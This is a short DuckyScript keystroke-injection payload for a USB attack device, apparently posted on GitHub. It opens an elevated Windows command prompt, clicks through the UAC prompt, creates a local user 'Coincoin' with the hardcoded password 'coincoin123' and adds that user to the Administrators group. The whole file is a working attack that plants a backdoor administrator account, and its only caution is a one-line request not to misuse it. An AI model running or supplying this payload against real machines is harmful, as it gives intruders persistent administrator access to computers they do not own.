```
REM Author      : https://github.com/TheTeasel
REM Description : Create user with administrator privileges
REM             : You may want to change the DELAY depending on the speed of the targeted machine
REM             PLEASE DO NOT USE THIS SCRIPT FOR HARMFUL PURPOSES
DELAY 1000
REM Open Windows cmd as administrator
GUI r
DELAY 500
STRING powershell Start-Process cmd -Verb runAs
ENTER
DELAY 1500
ALT o
REM Create user Coincoin with password coincoin123
DELAY 500
STRING net user /add Coincoin coincoin123
ENTER
REM Add user to administrators
DELAY 500
STRING net localgroup administrators Coincoin /add
ENTER
REM Close the cmd
DELAY 250
ALT F4
```